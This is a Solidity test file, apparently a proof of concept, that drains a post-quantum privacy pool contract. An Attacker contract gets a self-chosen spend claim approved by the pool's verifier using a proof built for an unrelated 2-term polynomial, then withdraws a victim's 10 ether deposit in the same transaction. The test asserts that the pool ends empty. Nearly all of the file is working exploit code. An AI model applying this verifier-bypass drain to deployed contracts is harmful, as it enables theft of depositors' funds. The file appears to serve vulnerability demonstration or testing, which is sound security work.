// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;
import "../src/LeanPcs8288Verifier.sol";
import "../src/PqPrivacyPool8288.sol";

interface Vm {
    function readFile(string calldata) external view returns (string memory);
    function parseBytes(string calldata) external pure returns (bytes memory);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envOr(string calldata, uint256) external view returns (uint256);
    function deal(address, uint256) external;
    function prank(address) external;
}

/// Attacker: approves a self-chosen DepClaim96 with an honestly generated WHIR proof for a
/// 2-term polynomial, then spends it against the pool in the same transaction.
contract Attacker {
    function run(LeanPcs8288Verifier v, PqPrivacyPool8288 pool, uint8 pid, bytes calldata proof,
                 bytes32 root, uint64 epoch, uint256 fee) external {
        bytes memory claim96 = pool.encodeSpendDepClaim96(root, keccak256("nf0"), keccak256("nf1"),
            keccak256("cm0"), keccak256("cm1"), fee, epoch);
        v.verify8288BatchProfile(keccak256(claim96), 1, pid, proof);
        pool.spend2In2Out(root, keccak256("nf0"), keccak256("nf1"), keccak256("cm0"), keccak256("cm1"),
            fee, epoch, payable(address(this)), true, "", "");
    }
    receive() external payable {}
}

contract DrainTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_bytes32(string, bytes32);
    event log_named_uint(string, uint256);

    function testDrain() public {
        uint8 pid = uint8(vm.envOr("PID", uint256(1)));
        LeanPcs8288Verifier v = new LeanPcs8288Verifier();
        PqPrivacyPool8288 pool = new PqPrivacyPool8288(address(v),
            0x60081ab683b12e90f443a42ecd0a83a008d87cf93cc7b31e2b970575fdba5d07);
        address victim = address(0xBEEF);
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        pool.deposit{value: 10 ether}(keccak256("victim-note"));

        Attacker atk = new Attacker();
        bytes32 root = pool.currentRoot();
        uint64 epoch = pool.currentEpoch();
        bytes memory claim96 = pool.encodeSpendDepClaim96(root, keccak256("nf0"), keccak256("nf1"),
            keccak256("cm0"), keccak256("cm1"), 10 ether, epoch);
        emit log_named_bytes32("depsHash to forge", keccak256(claim96));

        string memory f = vm.envOr("PROOF", string("proofs/drain-mca.hex"));
        if (bytes(f).length == 0) return; // first pass: only print depsHash
        bytes memory proof = vm.parseBytes(string.concat("0x", vm.readFile(f)));
        atk.run(v, pool, pid, proof, root, epoch, 10 ether);

        emit log_named_uint("attacker balance (wei)", address(atk).balance);
        emit log_named_uint("pool balance (wei)", address(pool).balance);
        require(address(atk).balance == 10 ether && address(pool).balance == 0, "drain failed");
    }
}
